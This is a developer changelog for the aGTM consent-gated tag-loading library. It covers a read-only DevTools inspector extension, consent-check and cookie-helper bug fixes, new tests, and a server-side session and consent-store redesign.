- **Critic-round hardening (F-56…F-66)**: reader clones `config`/`consent`/`session.raw`/
  `attribution` **per field** via `safeObj` (one non-serialisable value no longer fails the whole
  snapshot → `{loaded:false}`); dataLayer row `#`/expand-key uses the **absolute** index (stable
  when the 150-tail window slides); base64-encoded POST bodies are recognised as binary and
  gunzipped; `aeBrute` gets a memo-guard in the detail path; the network classifier no longer
  mislabels a foreign `/gtm.js` or bare `/collect`; internal-log `hasObj` tracks the shown object;
  an event-less `{ecommerce:…}` push is categorised E-Commerce; a consent-/attribution-only preset
  session is no longer shown "empty"; event-table expand keys include the list index; the network
  search caret is preserved mid-string; and dead code + a GCM `declare` column were cleaned up.

### Added — aGTM Inspector (Chrome DevTools extension)

A new read-only DevTools panel under `devtools-extension/` (MVP, Apache 2.0) for
the people who build, validate, and debug a tracking integration. It surfaces
aGTM's internal state live in six tabs: **Consent** (`aGTM.d.consent`,
`session_status`, consent hashes, active CMP — "does GTM load, and why not?"),
**Events** (the `aGTM.d.f` queue, dispatched `aGTM.d.dl`, and the decoded `aGTM.l`
log, with `_noConsent`/`_noDLPush`/`_post` flags per event), **GTM** (container
injection status from `aGTM.c.gtm` + `aGTM.d.gtmLoaded`), **Session** (session
source + `aGTM.d.attribution`), **Config** (`aGTM.c` with highlighted config
traps), and **Netzwerk** (gtm.js / `/aGTMconsent` / `/aGTM.js` / sources / GA hits
via `chrome.devtools.network`).

It reads the page only through `chrome.devtools.inspectedWindow.eval()` (running
`reader.js` in page context, read-only) and `chrome.devtools.network` — so
`manifest.json` declares **no** `permissions` and **no** `host_permissions`.
Distribution is "load unpacked" from the repo (no Chrome Web Store review needed);
a store listing is an optional later step. It is the human-facing companion to the
`live-inspector` skill. See `devtools-extension/README.md`.

The panel is strictly read-only and reviewed for panel-context XSS (every
page-derived value is HTML-escaped). The network classifier lives in a separate,
unit-tested module (`netclassify.js`, `test/devtools/netclassify.test.js`) and
recognises both reverse-proxy (`/rp/tp/…`) and dedicated/root-hosted sGTM domains
without sweeping in first-party traffic. The reader snapshot is hardened so a
single non-serialisable logged object can't fail the whole snapshot.

### Changed — aGTM Inspector: finer network classification within the sGTM scope

The generic "sGTM/aEvents" label is split: the real **aEvents** endpoint (`…/ae`) is labelled
`aEvents`, the sGTM first-party **service-worker** bootstrap (`/_/service_worker/…/sw_iframe.html`,
reverse-proxied by the customer) `sGTM SW`, and everything else on the learned sGTM path stays
generic `sGTM` — so the service-worker iframe is no longer mislabelled as an event.

### Fixed — aGTM Inspector: aEvents false positives, gzip garbage, payload decoding

- **No more aEvents false positives**: a decoded payload is only treated as aEvents when it
  is a plain object carrying a known aEvents field (`event`/`event_name`/`ae_timestamp`/
  `page_location`) — a Clarity `collect` JSON array (`[…]` / `{0:…,1:…}`) no longer gets an
  `aEvents ✓` badge.
- **No more gzip mojibake**: the HAR body string can be a *lossy* UTF-8 decode of the real
  bytes, so a "successful" inflate can still be garbage. The decompressed output is now
  validated as text — if it isn't, the panel shows a clean note instead of control-char
  soup.
- **Payload section decodes in place**: the separate "aEvents (entschlüsselt)" section is
  gone; the **Payload** section itself now shows the decoded aEvents event (so expanding
  the payload always shows plaintext, not the raw `{"q":…}`).

### Added — aGTM Inspector: scroll anchoring + persisted settings

- **No more scroll jumps**: the streaming tabs (Events / dataLayer / Network) prepend new
  rows at the top on each poll; the panel now anchors the scroll position so the view only
  jumps when you're at the very top — scroll down and it stays put as new rows arrive.
  Switching tabs resets to the top.
- **Settings persist across sessions** via `localStorage` (no extra manifest permission):
  the Network "nur aGTM-relevant" toggle and hidden hosts (e.g. Clarity ticked off) are
  restored next time you open the panel.

### Added — aGTM Inspector: aEvents payload decoding

The Network tab now **decodes aEvents payloads**. The aEvents webGTM tag sends events as
`?e=<JSON>` (plain) or `?q=<enc>` (obfuscated: Base64 → Caesar shift over a URL-safe
alphabet, `~` at position 3 encoding the stripped padding, `shift = salt%63+1`). The panel
decodes both — for the obfuscated form it **brute-forces all 63 possible shifts** and keeps
the one that yields valid JSON, so **no salt is needed**. Handles both transports: the
URL-query GET pixel **and** the XHR/POST body (`{"q":…}` / `{"e":…}`, used by the
reverse-proxied `…/ae` endpoint). The decoded event object is shown as its own collapsible
"aEvents (entschlüsselt)" detail section, its event name appears under the type badge, and a
preview surfaces the event + consent signal + custom params inline (badge `aEvents ✓`).
Verified against the real `enc()` scheme (all padding cases + UTF-8) and a live payload.

### Added — aGTM Inspector: network filtering, property IDs, gzip-decoded previews

Sixth polish round on the DevTools panel:
- **Network filtering**: a search box (free-text over URL/type/event/ID; prefix `-` to
  exclude, e.g. `-clarity` to hide Microsoft Clarity) plus per-host checkboxes to toggle
  whole hosts on/off. The search field keeps focus/caret across the live re-render.
- **Property / measurement / stream ID** (`id` for GTM/gtag, `tid` for GA4/Ads collect)
  is printed under the type badge next to the event name.
- **Decoded payload in the preview line**: gzip `collect` bodies are now decompressed
  eagerly so the row preview shows the real body (marked `gunzip`), not just a note.

### Added/Fixed — aGTM Inspector: sent consent payloads, vendor state, gzip-safe network

Fifth polish round on the DevTools panel (all UI/reader; still read-only):
- **Sent consent payloads**: each `default`/`update`/`declare` row in the Consent-Mode
  sequence is now **click-to-expand** into the full object that was actually pushed
  (not just the per-category chips).
- **Vendor consent state** (where synchronously readable, read-only): the vendor box
  now shows GPC (`navigator.globalPrivacyControl`), the TCF string (cookie
  `euconsent-v2`), US-Privacy (`usprivacy`), and Amazon ACS (`amzn_consent`) — with a
  clear note that live TCF/GPP values need async APIs a read-only reader must not drive.
- **dataLayer consent markers**: `gtag('consent', default|update|declare, …)` pushes are
  called out inline in the dataLayer timeline as highlighted `⚑ consent …` markers (full
  object expandable), so you see *when* each consent command was sent relative to events.
- **Fixed — gzip/binary POST bodies no longer render as mojibake**: GA4/sGTM `collect`
  bodies are frequently gzip-compressed (magic `1f 8b`); the panel now detects binary/gzip
  payloads and shows a `binär / gzip · N Bytes` note (in both the inline preview and the
  expanded detail) instead of garbled text, and skips `en`-extraction on such bodies.
- **GET-parameter fallback**: when a request has no readable body, the full decoded query
  string is shown as the payload substitute (so a gzip'd `collect` POST still surfaces its
  `v`/`tid`/`cid`/`gcs`/`gcd`/`en`… query signals).
- **Consent tab: restored the per-category state table** (Kategorie · aktuell · default ·
  update · implicit) as the "Gesamtzustand" view — the earlier, clearer layout — columns
  now cluster tight next to the category — kept alongside the sequence flow above it.
- **Consent sequence works for GTM-template CMPs**: when consent is set via the sandboxed
  GTM Consent API (`setDefault/updateConsentState`) instead of `gtag('consent',…)`, there
  are no dataLayer commands — the flow is now reconstructed from `google_tag_data.ics`
  (declare/implicit/default/update per category) so it's no longer empty.
- **Network detail split into separate collapsible sub-sections** (General, Query-String,
  Request-/Response-Header, Payload) instead of one JSON blob; the Payload section
  JSON-highlights when parseable and falls back to the GET params when there's no body.
- **Vendor activity state**: vendors without a readable consent API (Meta, TikTok,
  Pinterest, Criteo, UET, LinkedIn, Snap, X) now show `aktiv (Cookie)` when their tracking
  cookie is set (pixel fired → post-consent) as a pragmatic state proxy.
- **gzip/binary payloads are now decompressed** — the panel reconstructs the request
  body bytes and runs them through the native `DecompressionStream('gzip')`, so a GA4/sGTM
  `collect` POST shows its real decoded body (falls back to the note if decoding fails).
- **Microsoft UET readable consent state** — reads `uetq.uetConfig.consent.adStorageAllowed`
  so UET shows real `ad_storage granted/denied` (the only non-Google vendor with a JS getter).
- **Consent commands surfaced even when above the dataLayer tail window**, and
  `gtm.init_consent` (GTM-template consent init) is marked inline; the vendor rows expand
  into richer per-vendor detail (signal, reads-TCF, DACH gating note); the GCM table columns
  cluster tight next to the category.

### Added — aGTM Inspector: consent-mode sequence, vendor detection, dataLayer categories

Fourth polish round on the DevTools panel (all UI/reader; still read-only):
- **Google Consent Mode sequence** on the Consent tab: reads the `gtag('consent',…)`
  commands from the dataLayer and lays out the flow — **declare / implicit (Google
  default)** → **default** → **update**, each in order (numbered when repeated), with
  per-category granted/denied chips — then the **final per-category state** (`update >
  default > declare/implicit`) with the last-changed timestamp and detected region.
- **Non-Google vendor/framework detection**: a box that flags which consent frameworks
  and vendor pixels are present on the page (TCF `__tcfapi`, GPP `__gpp`, USP, GPC, and
  Meta/Microsoft-UET/TikTok/LinkedIn/Pinterest/Amazon/Criteo/Snap/X) and the consent
  signal each expects — sourced from the maintainer's consent-mode research notes.
- **Coloured dataLayer categories**: each push is tagged and colour-coded — aGTM, GTM,
  E-Commerce (GA4 ecommerce events / `ecommerce` key), Pageview, Consent, gtag command,
  or Message.
- **Network event name + payload**: the request's event name (`en`, from query or POST
  body) is printed under the type badge, and a compact payload preview is shown inline
  under the URL (full body still in the expand view).

### Added — aGTM Inspector: Google Consent Mode box, smart URLs, inline previews

Third polish round on the DevTools panel (all UI/reader; still read-only):
- **Google Consent Mode box** on the Consent tab: reads GTM's internal
  `google_tag_data.ics.entries` and shows the effective per-category status
  (`ad_storage`, `analytics_storage`, `ad_user_data`, … derived as
  `update > default > implicit`) with granted/denied chips + the detected region.
- **Smart, colourful network URLs**: dimmed host, emphasised path, and the meaningful
  GTM/GA4/consent query params (`id`, `en`, `gcs`, `gcd`, `dma`, …) surfaced as chips
  with a "+N Param" overflow count.
- **Inline object previews**: event rows (dispatched/queue/dataLayer) show a compact,
  dimmed preview of the object's notable fields to the right of the event name, using
  the remaining row width (full object still one click away).
- **Config runtime-diff**: the Config tab now shows what aGTM derived/changed at
  runtime (first snapshot → current) as a `neu`/`geändert`/`entfernt` table, so you can
  see e.g. a browser-derived `consent_store_url` or container `hasLoaded` flip.
  (A precise integrator-input-vs-effective diff would need a small `aGTM.f.config`
  hook — deliberately not added so the sGTM base64 blob stays untouched.)
- **Tighter tables** (narrow columns cluster left, the event/URL column takes the
  rest), internal-log column order reworked (Zeit · Event · Meldung · ID · ×), and the
  dataLayer relationship column relabelled `(a)GTM` right after the index.

### Added — aGTM Inspector: dataLayer tab, log bundling, se_data fallback, expandable network

Second polish round on the DevTools panel (all UI/reader; still read-only):
- **New dataLayer tab.** Shows the real `window[gdl]` contents (click-to-expand),
  each push badged by its aGTM relationship: *via aGTM* (`aGTMts` → came through
  `aGTM.f.fire()`), *repeated* (DL-Repeat tag), `_noConsent`/`_post`, and
  GTM-/aGTM-internal events.
- **Internal log is bundled with counts.** `aGTM.l` entries are grouped by id+event,
  so the ~2s consent poll's repeated `m2`/`m3` collapse into one counted row
  (`×N`, latest-first) instead of flooding the table; the id chip is coloured by type
  and the *which event* column now surfaces (`m7`/`m9` carry the event, `m2`/`m3`
  carry the consent object).
- **Session `window.se_data` fallback.** When `aGTM.d.session` is empty the panel
  looks for a site session object (`window.se_data`, as on example.net) and shows it.
- **Expandable network rows.** Each captured request expands into full request/
  response detail (headers, mime, timing, server IP, capped POST body) — useful for
  eyeballing an sGTM event POST.
- **Colourful JSON everywhere.** Session, Config, and every expanded object now use
  the syntax highlighter; the Config tab is relabelled as the *effective* config.
- **Compact tables** and a clearer "Message" label for event-less pushes.
- **Coverage:** an integration smoke test (`test/devtools/panel-smoke.test.js`) evals
  the four panel scripts against a fake DOM/chrome and renders every tab, guarding
  against renderer regressions.

### Added — aGTM Inspector: downloadable ZIP, expandable objects, richer GTM tab

Follow-up polish for the DevTools panel:
- **Downloadable ZIP.** `./scripts/pack-devtools-extension.sh` bundles the extension
  into `aGTM-Inspector.zip` (extracts to a clean `aGTM-Inspector/` folder) so it can
  be grabbed and "load unpacked" without cloning. It is a derived artifact — rerun
  the script after any change (not wired into `build.sh`; the panel is off the
  ES5/build path).
- **Click-to-expand objects.** Event-Log (`aGTM.d.dl`) and queue rows expand into a
  syntax-highlighted full event object; the decoded internal log (`aGTM.l`) now shows
  *which event* (`obj.event`) each entry belongs to and expands into the full logged
  object. The highlighter is a pure, unit-tested module (`jsonview.js`,
  `test/devtools/jsonview.test.js`) — every token is HTML-escaped (no panel XSS).
  The reader re-attaches `aGTM.l[].obj` but clones each entry **individually** so one
  non-serialisable logged object degrades to a sentinel instead of failing the whole
  snapshot (keeps the F-55 robustness guarantee).
- **Queue is no longer misleading after consent.** Once consent is present / GTM is
  injected, the "waiting for consent" queue is relabelled as **history** (its events
  were already replayed as `hastyEvents`; `aGTM.d.f` is not cleared after inject).
- **Richer GTM tab.** Adds live `dataLayer` length, per-container load mode
  (Google / custom-sGTM / inline base64 + env), and a DOM-level list of the actually
  injected `<script id="aGTM_tm_…">` tags with their load host — proof of what really
  loaded and from where.

### Added — Claude Code skills for contributors & integrators

The repo now ships four [Claude Code](https://claude.com/claude-code) skills
under `.claude/skills/` (Apache 2.0, available automatically on clone):
`cmp-integration` (add/fix/test a CMP `consent_check`), `config-builder` (generate
a correct `aGTM.f.config({…})` + init snippet and check it against the common
traps), `integration-check` (diagnose & audit a configured integration), and
`live-inspector` (drive a real browser to run a live end-to-end consent-flow check
via the Claude-in-Chrome extension or the Chrome DevTools MCP). See
`.claude/skills/README.md` for install & usage.

### Fixed — comma-strip completed across remaining CMP consent checks (F-51b)

Five more CMP consent checks pushed human-readable service/purpose names into
the comma-delimited consent string without stripping embedded commas, so a name
like "Meta Platforms, Inc." would split into phantom entries and cause a consent
mismatch: `cc_matomo`, `cc_shopware5_cookie`, `cc_usercentrics3`,
`cc_jtl_eu_cookie` and `cc_shopware_acris_cookie`. All now strip with `/,/g`
behind a `typeof === 'string'` guard (same pattern as `cc_ccm19`/`cc_usercentrics`),
closing the comma class repo-wide. `./build.sh` re-synced the four embedded
template copies automatically via the F-52 mechanism. New discriminating harness
tests in `test/cmp/comma_strip.test.js`.

### Fixed — ES5 compliance in `cmp/cc_shopify_consent.js` (F-53)

The Shopify consent check used an ES6 arrow function in the
`Shopify.loadFeatures` callback. Since terser (`--ecma 5`) minifies but does not
transpile, the arrow survived into `cmp/cc_shopify_consent.min.js` (and the
embedded sGTM template value), breaking the repo's ES5-only rule and very old
browsers (IE11). Replaced with a plain function expression (behaviourally
identical — the callback uses neither `this` nor `arguments`). Rebuild
re-synced the embedded template copy automatically via the F-52 mechanism.

### Fixed — sGTM Client template re-syncs embedded CMP `consent_check` codes (F-52)

The sGTM Client template (`sgtmClient/template.tpl`) embeds one minified
`consent_check` function per CMP as its "Used CMP (Consent Tool)" SELECT option
`value` — the production copy the Client injects inline into `/aGTM.js` for
Client users. Nothing rebuilt these from `cmp/*.min.js`, so CMP fixes never
reached Client users until manually patched (5 codes had drifted, including the
F-51 comma-strip fix in Usercentrics v2). `scripts/update-sgtm-template.js` now
regenerates all 23 embedded values from the freshly minified `cmp/*.min.js` on
every `./build.sh`, and a new drift-guard test (`test/cmp/template-sync.test.js`)
fails CI if any embedded value ever diverges from its source again. Shared
mapping/extraction logic lives in `scripts/cmp-sync-lib.js` so the writer and the
guard cannot disagree.

### Added — passive/throttle options for `aGTM.f.evLstn` (Core Web Vitals)

`aGTM.f.evLstn(el, ev, fct, opts)` gained an optional 4th argument
`{ passive, throttle }` (ignored for `message` listeners). Passive listeners
never block scrolling/touch (better INP, no scroll jank) and are only used when
the browser actually supports the option (`aGTM.f.passiveSupported()`, cached);
`throttle` (ms) coalesces high-frequency events via the new `aGTM.f.throttle()`
(leading+trailing) so a handler's layout reads run at most once per window. The
Scroll and Pageview GTM templates now register their `scroll`/`resize`/
interaction listeners passive + throttled. Backward compatible (the option is
opt-in; existing 3-argument calls are unchanged).

### Fixed — `aGTM.f.gc()` cookie read: escape + left-anchor the name (F-45)

Reading a cookie built `new RegExp(n + "=([^;]+)")` with the name neither
regex-escaped nor left-anchored. Two consequences: a name that is a suffix of
another cookie name matched inside it (reading `b` returned the value of `ab=…`),
and a name containing a regex metacharacter matched the wrong cookie or — for an
unbalanced token like `a(b` — threw an uncaught `SyntaxError` (the RegExp was
built before the `try`). The name is now escaped and anchored to a cookie
boundary (`(?:^|;\s*)`, non-capturing so the value stays `match[1]`), and a
type guard returns `null` for empty/non-string names. Found by the F-45 helper
unit tests; verified by an independent critic (16-case battery). Discovered
latent, pre-existing (not a v1.5 regression).

### Fixed — CMP name comma-stripping only removed the first comma (F-51)

Three CMP `consent_check` implementations stripped commas from
service/purpose/vendor names with `name.replace(',', '')`, which — with a
string first argument — only replaces the **first** occurrence. Because the
consent state is stored as a comma-delimited, comma-wrapped string, a name
containing two or more commas kept an embedded comma and was later split into
two entries, causing a consent mismatch (a configured `gtm*` requirement would
not match → GTM stays blocked) or a distorted consent hash/store. Reachable
with e.g. IAB-TCF vendor names like "Amazon.com, Inc." (Sourcepoint). Fixed to
a global replace (`/,/g`) in `cc_usercentrics.js`, `cc_sourcepoint.js`, and
`cc_cookiefirst.js`, matching the already-correct `cc_ccm19.js`.
`cc_consentmanager.js` pushed the TCF purpose/vendor `name` with **no** comma
stripping at all (same class) — now stripped with a type guard and `id`
fallback. CMP files are separate on-demand scripts, so this does not affect the
embedded library blob.

### Fixed — consent-gate fail-open in `aGTM.f.chelp()` (F-49, security)

The core consent gate that decides `gtmConsent` (GTM loads only if every
configured `gtmPurposes`/`gtmServices`/`gtmVendors` requirement is granted)
could **fail open**. `chelp(need, given)` guarded its check with
`if (need && given)`, so a configured requirement checked against an **empty**
granted string (`""`) skipped the check entirely and returned `true` — GTM
loaded even though the required category had not been consented. This was
reachable with CMPs that emit a bare `""` for a fully-denied category
(Cookiebot, Usercentrics v2/v3, CCM19), whenever an integrator uses the
`gtm*` requirement feature. The gate is now fail-closed: a requirement set
against an empty grant is not satisfied (aligned with the sibling `evalCons`).
No requirement configured (`need` empty) still returns `true`, so integrators
that do not use the feature are unaffected; the server-side `blocked`
auto-denial signal is now honoured correctly instead of being bypassed.
Found by the round-3 helper unit tests; verified by an independent critic
(fail-open real + reachable, no fail-closed regression). Discovered latent,
pre-existing (not a v1.5 regression). New `test/consent_helpers.test.js`.

### Fixed — `aGTM.f.pageinfo()` word count inflated by whitespace nodes (F-50)

`pageinfo`'s recursive text-node walker counted
`textContent.trim().split(/\s+/).length` without an empty guard —
`"".split(/\s+/)` yields `[""]` (length 1), so every whitespace-only text
node (the indentation between tags) was counted as one word, inflating the
word count several-fold on a typical nested page. Now guarded to skip empty
text nodes. Feeds the Content-Counter GTM variable; metric-only, no consent
or tracking impact. Found by the round-3 helper unit tests.

### Fixed — `aGTM.f.urlParam()` query-parameter read: escape the name (F-47)

Sibling of the gc F-45 fix. `aGTM.f.urlParam(name, url)` interpolated `name`
into `new RegExp("[?&]" + name + "…")` unescaped, so a name containing a regex
metacharacter could match the wrong parameter (`a.b` matching `axb=`) or crash
the RegExp constructor before any `try` (`a(b` → unbalanced group →
`SyntaxError`). The name is now regex-escaped and a type guard returns `null`
for empty/non-string names. No anchoring is needed — the leading `[?&]` and
trailing `=` already fence the name to a full query-parameter boundary. All
callers pass literals (`aGTMoptout`, `gtm_debug`), so there was no runtime
risk; the latent trap is now closed. Verified by two independent critics.

### Fixed — `aGTM.f.sc()` cookie write: encode value, reject unsafe name (F-45 sibling)

Rounds out the cookie-helper hardening symmetric to gc's read-side fix. `sc()`
wrote the name and value verbatim, so a `";"`/`"="` in the value corrupted the
cookie string (gc's `[^;]+` then truncated the read at the first `";"`). The
value is now URL-encoded on write — symmetric with gc's `decodeURIComponent` on
read, so separators in a value round-trip cleanly — and a name carrying
`";"`/`"="`/whitespace is rejected (no-op) instead of writing a corrupt cookie
(gc reads by the raw, non-decoded name, so an encoded name could not be read
back). `encodeURIComponent` is identity on the literal `"0"`/`"1"` values the
callers pass, so there is no regression.

### Added — test coverage sweep (GTM templates + core library helpers)

- **GTM template `___TESTS___` sweep (F-41):** every GTM template that had an
  empty `scenarios: []` now carries real Tests-tab scenarios — all 13 web
  templates (click, form, scroll, pageview, copy, timer, consent-mode,
  iframe-support, dl-repeat, the core `aGTM Tag`, and the Consent-Check/
  Consent-Info/Content-Counter variables) plus the sGTM Client (9 scenarios for
  the synchronously reachable consent-store surface). Each scenario is
  discriminating (fails if its fix is reverted); the config-building path of the
  sGTM Client stays E2E in the `internal/api` smoketest (structurally not
  unit-testable in the GTM Tests tab, F-44).
- **Core library helper unit tests (bun):** added coverage for pure helpers that
  previously had none — `consent_serialize` (the load-bearing consent-hash
  serialization gating the consent-store POST), the `rTest`/`rMatch`/`rReplace`
  (+`vSt`) regex helpers used by every template, `sStrf` (safe stringify incl.
  circular-reference fallback), and `gc`/`sc` (cookie get/set).
- **Round-2 helper unit tests:** direct coverage for six further pure helpers
  that had none — `strclean`, `an` (assign-or-default via `hasOwnProperty`),
  `vOb` (valid-object check incl. circular-reference fallback), `getVal`
  (window/document/location accessor + its guards), `propset`, and `isIFrame`.
  Plus `urlParam` (`test/urlparam.test.js`) and the sc separator-encode
  round-trip cases.
- **Round-3 helper unit tests:** `chelp`/`evalCons` (the consent gate — this
  round surfaced the F-49 fail-open), `pageinfo` (word/image counting — surfaced
  F-50), `aGTM_event` (dataLayer event-object builder), `timerfkt` (timed-event
  computation), `proxySupport`, `log`, and the DOM-wrapper guards
  (`getNodeAttr`/`newNode`/`delNode`).
- Test suite now at **346 tests across 27 files** (`bun test`).

### Added — Integrator Data Contract documentation

New [README-for-Integrators.md](README-for-Integrators.md): a standalone guide for
**web GTM** and **server-side GTM** developers/agents describing the aGTM data surface —
what the library writes into the `aGTM` object (`aGTM.d.session`, `aGTM.d.consent`,
`aGTM.d.attribution`, `session_status`), which dataLayer lifecycle events it emits
(`aGTM_ready`, `aGTM_consent_update`, `aGTMparams`/`aGTMconsent`), how to read/set session,
consent (incl. `consent_events`/`run_cc`/`_noConsent` and the diff/store flow) and
sources/attribution, plus the POST transport and `/aGTMconsent` contracts. Cross-linked
from `README.md` and `README-for-Developers.md`.

### Session feature redesigned (server-side, single source of truth)

The client-side session fetch + auto-denial machinery from earlier v1.5
prereleases is gone. Session and consent state are now driven entirely
by the sGTM Client; aGTM consumes a pre-populated `cfg.session` object
in the library response and pushes consent diffs to a dedicated endpoint.
See [SESSION-REDESIGN.md](SESSION-REDESIGN.md) for the full design.

**Removed (no migration code, v1.5 was unreleased):**
- Functions: `aGTM.f.session_fetch`, `aGTM.f.session_apply_denial`, `aGTM.f.xfetch`
- Config keys: `session_url`, `session_wait`, `session_timeout`, `session_gtm_on_deny`, `session_consent_url`, `session_deny_service`
- Data keys: `aGTM.d.session_ready`, `aGTM.d.consent_sent`
- Old `session_status` enum values: `"ok"`, `"invalid"`, `"error"`, `"timeout"`, `"inactive"`, `"preset_uid"`
- sGTM Client Template parameters: `presession_api_url`, `session_gtm_on_deny`, `session_deny_service`, `consent_url`

**Added — config keys (aGTM library):**
- `consent_store_url` — POST endpoint for consent diffs. When the library is served by the sGTM Client, the URL is built browser-side at config time from `document.currentScript.src` + the fixed path `/aGTMconsent` — works under any reverse-proxy prefix transparently.
- `consent_store_enc` — encrypt the consent-store POST payload with `session_salt`
- `consent_poll_ms` — interval (ms) for the periodic CMP state-change poll started after init success. Default `2000`. `0` disables polling.
- `session` — pre-populated session object from the sGTM Client. Accepted with `sid` OR `consent`.

**Added — functions (aGTM library):**
- `aGTM.f.consent_serialize(c)` — stable, sorted, blacklist-based serialization for diff detection. Excludes `gtmConsent`, `blocked`, and empty/null values.
- `aGTM.f.start_consent_poll()` — starts the adaptive CMP poll after `run_cc('init')` succeeds. Idempotent. Gated on `consent_store_url + consent_poll_ms > 0`.

**Added — data keys (aGTM library):**
- `aGTM.d.consent_hash` — last successfully POSTed state hash (advances only on 2xx; supports retry on 5xx)
- `aGTM.d.last_consent_hash` — state-change hash, advances on every `run_cc()`. Gates `aGTM_consent_update` event + `consent_callback` so the periodic CMP poll does not flood the dataLayer when the consent state is stable.

**Redefined — `aGTM.d.session_status` lifecycle:**
- `""` — no `cfg.session` supplied (feature inactive)
- `"preset"` — `cfg.session` accepted, but no usable consent block — CMP path proceeds normally
- `"preset_with_consent"` — `cfg.session.consent` valid → seeded into `aGTM.d.consent`, GTM injects on the first tick (no CMP wait)
- `"synced"` — after `run_cc`: a CMP-driven consent change was diffed and successfully POSTed to `consent_store_url`
- `"confirmed"` — after `run_cc`: CMP-derived state matched the preset — server already had this consent, no POST sent

**Behaviour:**
- `aGTM.f.config()` preset gate: when `cfg.session.consent` is a valid object (`hasResponse: true`, `services: <string>`), it's deep-copied into `aGTM.d.consent`, the hash is seeded, and a synchronous `call_cc()` fires at the end of `config()` so GTM injects on the first tick — no 500 ms `consent_listener` wait. Requires `consent_check` to already be defined; `consent_listener` does a second sync attempt after the CMP file loads as a safety net.
- `aGTM.f.run_cc('update')` hardening: snapshots `aGTM.d.consent` before the B2 reset; restores on `consent_check` returning false. Makes the periodic poll safe even when the CMP is briefly unavailable.
- Diff/POST: end of every successful `run_cc()` (init AND update). Computes the hash once, gates `aGTM_consent_update` + `consent_callback` on `last_consent_hash`, gates the POST on `consent_hash`. Hash advances only on 2xx so 5xx triggers an automatic retry on the next tick. Payload skips empty/null values to stay symmetric with the hash.

**Adaptive CMP poll:** most CMPs (CCM19, Cookiebot, Usercentrics, Klaro in GTM-mode, …) emit consent-update events via direct `window.dataLayer.push()`, bypassing `aGTM.f.fire()` and the `consent_events` matcher. Wrapping `dataLayer.push` was rejected as fragile (later wraps by gtag etc. clobber it). Instead, after the first successful init, aGTM polls `run_cc('update')` every `consent_poll_ms` (default 2000). Snapshot/restore + hash-gated emit make this safe and quiet. Set `consent_poll_ms = 0` to disable and trigger updates manually from a CMP callback.

### sGTM Client redesign (Phase 1 + Phase 3)

- Single Session API call replaces the previous presession + session two-step. Same `uid` is used for the read AND the cookie write — consent persisted under it on one page is found on the next.
- Server-side auto-denial: when no consent is on file but the visitor is returning (`counter > 0`), the Client constructs a denial-consent block (`hasResponse: true, services: ',aGTMconsent,', gtmConsent: <auto_deny_load_gtm>, blocked: <auto_deny_load_gtm>`) and embeds it in `cfg.session.consent`. Replaces the old client-side `aGTM.f.session_apply_denial()`.
- New POST handler at fixed path `/aGTMconsent`: manages the user-ID cookie AND persists the consent into the Session API record (`POST /tp/session/{tenant}/{uid}/consent`) so the next library load returns it.
- Path is fixed (`CONSENT_STORE_PATH = '/aGTMconsent'`); the browser-facing URL is built browser-side from `document.currentScript.src` so reverse-proxy setups work without server-side knowledge.
- New template options: `consent_store_enabled` (boolean, default true), `consent_store_enc` (boolean), `session_salt` (number), `auto_deny_load_gtm` (boolean, default true).
- `aGTMversion` bumped 1.6 → 1.5 to match the redesign target.

### F→C user-ID promotion (sGTM Client + library handoff)

Returning the v1.3 behaviour of generating a stable cookie-based user ID once consent is granted, while keeping the v1.5 server-side-single-source-of-truth design. Earlier v1.5 builds wrote the `F$1$tenant$<hash>.<date>` fingerprint directly into the browser cookie on consent — that left api4sources / GA4 reports unable to distinguish real cookie users from unbound fingerprint visitors, and the daily-rolling fingerprint date was unstable across cookie-loss recovery.

The api4sgtm `/promote` endpoint (atomic Redis TxPipeline: session pointer migration + consent record write, smoketest steps 19-20) is now wired into both consent flows:

**1. Forward path — `/aGTMconsent` POST handler**: when the browser POSTs a consent diff with an `F.*` uid and the consent grants the configured services, the Client generates a new `C.1{lim}{tenant}{lim}{rand12}.{ms}` uid (where `{lim}` is the configured `fip_limiter`; the literal `C.` two-character prefix is mandated by api4sgtm), calls `POST {sessionApiUrl}/{tenant}/{F-uid}/promote` with `{new_user_id, consent}`, sets the new `C.*` cookie, and echoes the new uid in the response body. Skips the legacy `/consent` POST since `/promote` writes consent atomically.

**2. Lazy path — `/aGTM.js` GET handler (`afterSession`)**: when an existing visitor returns with an `F.*` cookie and the Session API already has stored consent (excluding server-side auto-denial via the `blocked` field), the Client promotes them on this request — no need to wait for the cookie to expire or for the user to re-interact with the CMP. One-shot per visitor.

**3. Library handoff** (`aGTM.js`): the consent-store XHR's `onreadystatechange` now parses the response body. If `response.uid` differs from `aGTM.d.session.uid`, the library adopts the new value so the next consent diff POST and any downstream consumers see the promoted uid. Defensive: try/catch around `JSON.parse`, type-guards against non-string `uid` field. No behaviour change for legacy server responses without a `uid` field.

Failure handling: `/promote` failures (404 / 400 / 5xx / network) fall back to the legacy F.* path so the user is never left in a broken state. `cookieMode='never'` skips promotion entirely (the new C.* could not be persisted browser-side and would be lost). 9 tests in `test/consent_store_uid_promote.test.js` cover the library-side adoption rules.

**Hardening pass after adversarial code review (BLOCKER + 3 HIGH findings):**

1. **`new_user_id` format.** api4sgtm `/promote` strictly validates `new_user_id` starts with literal `"C."` (per `internal/api/api4sgtm/team-spec.md` §"Promote / Migrate session"). The initial implementation built the C-prefix using `CFG.fipLimiter` (default `$`), producing `C$1$tenant$...` → 400 on every call → silent fallback to legacy F.* on every consent. Fix: hardcode the literal `C.1` prefix (so `new_user_id` always starts with `C.`), then use the configured `fipLimiter` for the rest — final shape `C.1{lim}{tenant}{lim}{rand12}.{ms}`. With the default `$` limiter the cookie reads `C.1$cl_example$987…` alongside the F-side `F$1$cl_example$<hash>.<date>`, byte-for-byte consistent after position 2.

2. **Encrypted-mode silent corruption.** When `consent_store_enc=true`, the request body shape is `{"q":"<enc>"}`. Server-side decryption is not implemented; the legacy parser would treat the blob as a flat object, fall back to the cookie value for uid, and build an empty consent block — `/promote` would then write that empty consent into the migrated session via full-replace semantics. Fix: `/aGTMconsent` now returns `501` with `{"ok":false,"err":"consent_store_enc not supported server-side"}` when `cp.q` is set without `cp.e`. Disable `consent_store_enc` until full-stack encryption support ships.

3. **Auto-denial gate too narrow.** The lazy-promote condition checked `consent.blocked !== true`, but the server-side auto-denial constructor sets `blocked: CFG.autoDenyLoadGtm` — when the admin's policy is "do not load GTM under auto-denial" (`auto_deny_load_gtm=false`), `blocked: false` would slip past the check and a non-consenting visitor would be promoted. Fix: detect auto-denial structurally (`services === ',aGTMconsent,'` sentinel OR `'blocked' in sessionConsent` regardless of value).

